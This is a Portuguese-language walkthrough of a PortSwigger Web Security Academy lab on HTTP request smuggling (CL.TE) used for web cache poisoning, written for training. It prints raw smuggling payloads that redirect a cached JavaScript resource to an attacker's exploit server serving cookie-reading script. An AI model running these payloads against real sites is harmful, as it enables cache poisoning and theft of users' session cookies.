# Lab 16 — Exploiting HTTP request smuggling to perform web cache poisoning

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-poisoning  
**Categoria:** HTTP Request Smuggling

## Objetivo
Envenenar o cache do servidor para que vítimas que carregam `/resources/js/tracking.js` recebam JavaScript malicioso do exploit server, executando `alert(document.cookie)`.

## Vulnerabilidade
**CL.TE com Web Cache Poisoning**: Combinando smuggling com o cache do CDN/front-end. A requisição smugglada `GET /post/next?postId=3` com `Host: exploit-server` faz o servidor emitir um redirect para o exploit server. O front-end associa esse redirect ao próximo recurso estático na fila (`/resources/js/tracking.js`) e o cache armazena a associação. Todas as vítimas subsequentes que carregam tracking.js recebem o redirect e executam o JS malicioso.

## Configuração do Burp Suite
- "Update Content-Length" habilitado (ou calcule o CL manualmente)
- Protocolo: HTTP/1
- Configure o exploit server antes de enviar o payload

## Passos para resolver
1. **Configurar exploit server:**
   - Path: `/post/next` (ou confirme o path correto testando o Passo 1)
   - Response body: `alert(document.cookie)`
2. Envie o Passo 1 para confirmar que o redirect é manipulável
3. Substitua o Host pelo seu exploit server e envie o Passo 2 repetidamente
4. Após enviar, faça `GET /resources/js/tracking.js` (Passo 3) para verificar se o cache foi envenenado
5. Se retornar 302 para seu exploit server → cache envenenado → lab resolvido automaticamente quando a vítima visitar o site

## Payload HTTP Raw

### Passo 1: Confirmar redirect manipulável (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 129
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: qualquer-host.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

*(Verifique se a segunda resposta inclui redirect para `qualquer-host.com`)*

### Passo 2: Envenenar o cache (enviar repetidamente)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 193
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: SEU-EXPLOIT-SERVER.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

### Passo 3: Verificar envenenamento do cache
```http
GET /resources/js/tracking.js HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
```
*(Se retornar 302 para seu exploit server → cache envenenado com sucesso)*

## Por que funciona
A cadeia de eventos completa:

```
1. Atacante smuggla: GET /post/next?postId=3 com Host: exploit-server
   → Back-end processa e retorna: 302 Location: https://exploit-server.net/post

2. O front-end estava aguardando resposta para a próxima requisição na fila: GET /resources/js/tracking.js
   → Associa o 302 (resposta do smuggled GET) a /resources/js/tracking.js

3. O cache do front-end armazena:
   GET /resources/js/tracking.js → 302 → https://exploit-server.net/post

4. Qualquer vítima que carregue tracking.js:
   → Recebe 302 → exploit-server.net/post → carrega alert(document.cookie)
   → JavaScript malicioso executa no contexto de web-security-academy.net
```

**Por que `postId=3` gera redirect:** a aplicação usa `/post/next` para navegar para o próximo post. Se `postId=3` é o último post, o servidor redireciona para a "página seguinte" usando o `Host` header para construir a URL de redirect — que é controlado pelo atacante.
